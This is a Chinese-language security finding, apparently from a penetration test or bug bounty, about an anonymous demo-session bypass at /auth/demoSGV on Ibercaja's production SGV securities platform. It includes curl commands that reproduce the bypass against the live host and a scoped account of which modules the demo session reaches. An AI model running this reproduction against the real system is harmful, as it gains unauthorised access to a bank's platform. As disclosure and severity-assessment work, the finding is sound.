# SGV 生产 /auth/demoSGV 匿名 demo 会话旁路

## 判据
- 目标为 WebFG 托管的 SGV 证券平台（页面内联 `Wfg_default`，`/js/routing` 匿名可读暴露 267 条 Symfony 路由，Servertag 形如 `mad02front0Xprod`），前置 Cloudflare。
- `/auth/{processId}` 授权路由：`processId=demoSGV` 是 demo 分支，直接回 `302 Location:/authenticated?code=1`，code 恒为 1，不经 `identidad.ibercaja.es` OIDC。
- 对外 demo 主机 `ibercaja.webfg.com/auth/demoSGV` 常被 CF 行政规则 403；生产 `sgv.ibercaja.es` 同路由匿名可达即视为绕过该保护。

## 一步复现（curl，带 cookie jar）
```
UA='Mozilla/5.0 ... Chrome/131'
curl -c jar -b jar -A "$UA" -H 'Referer: https://banca.ibercaja.es/' 'https://sgv.ibercaja.es/auth/demoSGV'
curl -c jar -b jar -A "$UA" 'https://sgv.ibercaja.es/authenticated?code=1'
curl -b jar -A "$UA" 'https://sgv.ibercaja.es/'
```

## 影响边界（务必先测，别高估）
- demo 会话可进客户证券模块：/misValores/cuentas（演示账户 Alias de prueba DemoSGV / ccv 2085...8456）、/misValores/posiciones_resultados?ccv=..&csrf=..、/misValores/ordenes、/boleta-confirmacion-demo 均 200（固定 2019 演示持仓）。
- 员工管理台 /consola/consolaAdmin/*、CMS /cms/*、写端点 save-grants-ooff/add-exception-ooff → 一律 200 42B "Session expired"（与匿名一致），未取得管理权限。
- 水平越权：posiciones_resultados 的 ccv 服务端按会话授权校验——demo ccv → 200，伪 ccv → 400，无法查真实客户账户。
- 无 RCE/文件写入面，无法落地 WebShell/隧道。

## 结论
匿名可获“功能完整的 demo 用户会话”，但仅限演示账户与客户投向模块，不触及真实客户数据或员工面。定 medium，勿直接升 high（升级需先证明能查任意/真实 ccv 或进 consola）。